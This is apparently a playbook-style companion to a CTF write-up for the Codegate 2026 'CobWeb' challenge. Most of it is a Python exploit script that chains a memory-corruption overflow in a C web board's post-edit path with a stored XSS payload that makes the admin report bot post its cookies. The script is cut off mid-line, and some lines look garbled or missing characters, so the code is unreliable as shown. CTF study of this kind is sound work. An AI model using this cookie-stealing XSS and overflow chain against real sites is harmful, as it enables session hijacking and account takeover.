# web/CobWeb

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EAEB70782B4DB579`
> Repository: CloudTronUSA/codegate2026-writeups
> Original path: pwn/cobweb.md
> Source: https://github.com/CloudTronUSA/codegate2026-writeups/blob/03a808133c21b217d4b56d02616ff70ae5d966ab/pwn/cobweb.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

This challenge is a custom web board written in C. The service flow is: 1. Connect to the launcher on 9883. 2. The launcher prints a per-instance app port like http://localhost:39404. 3. Connect to that printed port on the same host and interact with the board. The whole solve is a chain of: reverse the binary enough to understand auth, post rendering, and report behavior find a memory corruption bug in the edit path use it to turn our post into an admin-owned post put HTML/JS into that admin-owned post so the report bot executes it make the bot create a new post containing its cookies read the flag from /board

## Concept

This challenge is a custom web board written in C. The service flow is: 1. Connect to the launcher on 9883. 2. The launcher prints a per-instance app port like http://localhost:39404. 3. Connect to that printed port on the same host and interact with the board. The whole solve is a chain of: reverse the binary enough to understand auth, post rendering, and report behavior find a memory corruption bug in the edit path use it to turn our post into an admin-owned post put HTML/JS into that admin-owned post so the report bot executes it make the bot create a new post containing its cookies read the flag from /board

## Objective

Reproduce the documented solution for web/CobWeb and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Final Solve
- Final Solve (command 2)

## Tools

python, strings, file

## Phases

### exploitation: Final Solve

Run it:

```python
#!/usr/bin/env python3
import argparse
import random
import re
import socket
import string
import sys
import time
from typing import Dict, Optional, Tuple

FLAG_RE = re.compile(r"(?:flag|codegate2026)\{[^}]+\}")
PORT_RE = re.compile(rb"http://localhost:(\d+)")

def escape_html_len(text: str) -> int:
    total = 0
    for ch in text:
        if ch == "&":
            total += 5
        elif ch == "":
            total += 4
        elif ch == "'":
            total += 5
        elif ch == '"':
            total += 6
        else:
            total += 1
    return total

def build_overflow_content(post_id: int) -> str:
    payload_decoded = (
        ""
        "onload=_=>{t.value=document.cookie;f.submit()}"
    )
    payload_raw = payload_decoded

    for a_count in range(0, 16):
        for q_count in range(0, 5000):
            decoded = payload_decoded + ("A" * a_count) + ('"' * q_count) + '"'
            if escape_html_len(decoded) == 0x6000:
                return payload_raw + ("A" * a_count) + ('"' * q_count) + '"'
    raise RuntimeError("failed to build overflow content")

def recv_until_timeout(sock: socket.socket, timeout: float = 1.0) -> bytes:
    sock.settimeout(timeout)
    chunks = []
    while True:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            break
        if not chunk:
            break
        chunks.append(chunk)
    return b"".join(chunks)

def launch_instance(host: str, port: int = 9883) -> Tuple[socket.socket, int]:
    sock = socket.create_connection((host, port), timeout=5)
    sock.settimeout(5)
    data = b""
    deadline = time.time() + 5
    while time.time()  str:
    tail = "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(8))
    return prefix + tail

def parse_http_response(response: bytes) -> Tuple[int, Dict[str, str], bytes]:
    head, _, body = response.partition(b"\r\n\r\n")
    status_line = head.split(b"\r\n", 1)[0]
    match = re.search(rb"HTTP/\d\.\d (\d+)", status_line)
    if not match:
        raise RuntimeError(f"invalid response: {status_line!r}")

    headers: Dict[str, str] = {}
    for line in head.split(b"\r\n")[1:]:
        if b":" not in line:
            continue
        key, value = line.split(b":", 1)
        headers[key.decode("latin-1").strip().lower()] = value.decode("latin-1").strip()
    return int(match.group(1)), headers, body

def http_request(
    host: str,
    port: int,
    method: str,
    path: str,
    body: bytes = b"",
    cookie: Optional[str] = None,
) -> Tuple[int, Dict[str, str], bytes]:
    headers = [
        f"{method} {path} HTTP/1.1",
        f"Host: {host}:{port}",
        "User-Agent: exploit",
        "Connection: close",
    ]
    if body:
        headers.extend(
            [
                "Content-Type: application/x-www-form-urlencoded",
                f"Content-Length: {len(body)}",
            ]
        )
    if cookie:
        headers.append(f"Cookie: {cookie}")

    request = ("\r\n".join(headers) + "\r\n\r\n").encode() + body
    sock = socket.create_connection((host, port), timeout=5)
    sock.sendall(request)
    response = recv_until_timeout(sock, timeout=2.0)
    sock.close()
    return parse_http_response(response)

def extract_session_cookie(headers: Dict[str, str]) -> Optional[str]:
    set_cookie = headers.get("set-cookie")
    if not set_cookie:
        return None
    return set_cookie.split(";", 1)[0]

def register_and_login(host: str, port: int) -> Tuple[str, str, str]:
    username = random_cred("u")
    password = <REDACTED_SECRET>"p")

    status, _, _ = http_request(
        host, port, "POST", "/register", f"username={username}&password=<REDACTED_SECRET>".encode()
    )
    if status != 302:
        raise RuntimeError(f"register failed: {status}")

    status, headers, body = http_request(
        host, port, "POST", "/login", f"username={username}&password=<REDACTED_SECRET>".encode()
    )
    session_cookie = extract_session_cookie(headers)
    if status != 302 or not session_cookie:
        raise RuntimeError(f"login failed: {status} {body[:200]!r}")
    return username, password, session_cookie

def create_post(host: str, port: int, cookie: str, title: str, content: str) -> int:
    status, headers, body = http_request(
        host, port, "POST", "/post/new", f"title={title}&content={content}".encode(), cookie=cookie
    )
    if status != 302:
        raise RuntimeError(f"create post failed: {status} {body[:200]!r}")
    location = headers.
```

### exploitation: Final Solve (command 2)

Run it:

```bash
python3 solve.py --host {target_ip} --poll-seconds 20 --verbose
```

## Source

- Repository: `CloudTronUSA/codegate2026-writeups`
- Path: `pwn/cobweb.md`
- Commit: `03a808133c21b217d4b56d02616ff70ae5d966ab`
- URL: https://github.com/CloudTronUSA/codegate2026-writeups/blob/03a808133c21b217d4b56d02616ff70ae5d966ab/pwn/cobweb.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
